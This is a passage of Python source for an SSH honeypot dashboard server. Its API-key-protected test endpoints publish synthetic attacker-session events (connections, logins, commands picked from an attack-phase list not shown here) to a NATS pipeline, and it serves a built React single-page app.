        username = random.choice(["root", "admin", "deploy", "ubuntu"])
        event = _make_raw_event(
            "command.exec",
            f"sess-{random.randint(1000, 9999)}",
            src_ip,
            username,
            random.choice(["ssh-decoy-01", "ssh-decoy-02"]),
            datetime.now(UTC),
            cmd,
        )
        subject = f"cicdecoy.decoy.events.{event['event_type']}"
        if nc and nc.is_connected:
            await nc.publish(subject, json.dumps(event).encode())
            return {"status": "published_to_nats", "event_id": event["event_id"]}
        return JSONResponse({"error": "NATS not connected — pipeline unavailable"}, status_code=503)

    @app.post("/api/test/inject-session", dependencies=[Depends(require_api_key)])
    async def inject_test_session(event_count: int = 10):
        if not nc or not nc.is_connected:
            return JSONResponse({"error": "NATS not connected — pipeline unavailable"}, status_code=503)
        now = datetime.now(UTC)
        session_id = f"test-kc-{uuid.uuid4().hex[:8]}"
        src_ip = f"{random.choice([198, 203, 45, 91, 185])}.{random.randint(1, 254)}.{random.randint(1, 254)}.{random.randint(1, 254)}"
        decoy_name = random.choice(["ssh-decoy-01", "ssh-decoy-02"])
        geo = random.choice(SAMPLE_GEOS)
        username = random.choice(["root", "admin", "deploy", "ubuntu"])
        commands = []
        phases_to_use = random.sample(ATTACK_PHASES, min(len(ATTACK_PHASES), max(4, event_count // 2)))
        for phase_commands in phases_to_use:
            commands.append(random.choice(phase_commands))
            if len(commands) >= event_count:
                break
        while len(commands) < event_count:
            commands.append(random.choice(random.choice(ATTACK_PHASES)))
        elapsed = 0
        try:
            await nc.publish(
                "cicdecoy.decoy.events.connection.new",
                json.dumps(
                    _make_raw_event("connection.new", session_id, src_ip, username, decoy_name, now, geo=geo)
                ).encode(),
            )
            elapsed += random.randint(1, 3)
            await nc.publish(
                "cicdecoy.decoy.events.auth.success",
                json.dumps(
                    _make_raw_event(
                        "auth.success",
                        session_id,
                        src_ip,
                        username,
                        decoy_name,
                        now + timedelta(seconds=elapsed),
                        geo=geo,
                    )
                ).encode(),
            )
            for cmd in commands:
                elapsed += random.randint(2, 20)
                await nc.publish(
                    "cicdecoy.decoy.events.command.exec",
                    json.dumps(
                        _make_raw_event(
                            "command.exec",
                            session_id,
                            src_ip,
                            username,
                            decoy_name,
                            now + timedelta(seconds=elapsed),
                            cmd,
                            geo,
                        )
                    ).encode(),
                )
            elapsed += random.randint(1, 5)
            await nc.publish(
                "cicdecoy.decoy.events.session.end",
                json.dumps(
                    _make_raw_event(
                        "session.end",
                        session_id,
                        src_ip,
                        username,
                        decoy_name,
                        now + timedelta(seconds=elapsed),
                        geo=geo,
                    )
                ).encode(),
            )
        except Exception as e:
            logger.error("NATS publish failed: %s", e)
            return JSONResponse({"error": "Internal publish error"}, status_code=502)
        return {"status": "ok", "session_id": session_id, "events": len(commands) + 3, "source_ip": src_ip}


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
#  SPA Serving — Vite build output in static/
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

# Mount Vite's asset directory (JS/CSS bundles)
if (STATIC_DIR / "assets").exists():
    app.mount("/assets", StaticFiles(directory=str(STATIC_DIR / "assets")), name="assets")

# Serve other static files (favicon, etc.)
if STATIC_DIR.exists():
    app.mount("/static", StaticFiles(directory=str(STATIC_DIR)), name="static")


# SPA catch-all: serve index.html for all non-API routes
# This must be registered LAST so /api/* routes take priority.
@app.get("/{full_path:path}")
async def serve_spa(full_path: str):
    """Serve the React SPA for all non-API paths (React Router handles routing)."""
    # Redirect bare mount paths to their trailing-slash form so FastAPI's
    # ASGI sub-app mount can handle them (fixes GET /metrics for Prometheus).
    if full_path in ("metrics", "assets", "static"):
        return RedirectResponse(url=f"/{full_path}/", status_code=307)

    index_path = STATIC_DIR / "index.html"
    if index_path.exists():
        return FileResponse(str(index_path))
    return HTMLResponse(
        "<h1>Dashboard not built</h1><p>Run <code>npm run build</code> in the dashboard directory.</p>", status_code=404
    )
